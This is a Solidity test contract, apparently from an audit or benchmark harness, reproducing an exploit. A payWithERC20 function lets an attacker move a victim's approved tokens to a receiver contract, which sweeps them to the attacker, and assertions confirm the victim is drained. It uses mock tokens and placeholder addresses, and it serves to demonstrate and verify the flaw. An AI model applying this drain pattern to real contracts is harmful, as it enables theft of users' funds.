// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract DrainReceiver_277_L02_r1 {
    function sweep(address token, address to) external {
        MockERC20(token).transfer(to, MockERC20(token).balanceOf(address(this)));
    }
}

contract Exploit_277_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        DrainReceiver_277_L02_r1 receiver = new DrainReceiver_277_L02_r1();

        _setup(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _attack(victim, attacker, address(receiver));

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), 1000 ether, "attacker did not gain");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);

        mockToken.mint(victim, 1000 ether);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attack(address victim, address attacker, address receiver) private {
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000 ether, victim, receiver);

        DrainReceiver_277_L02_r1(receiver).sweep(address(mockToken), attacker);
    }
}
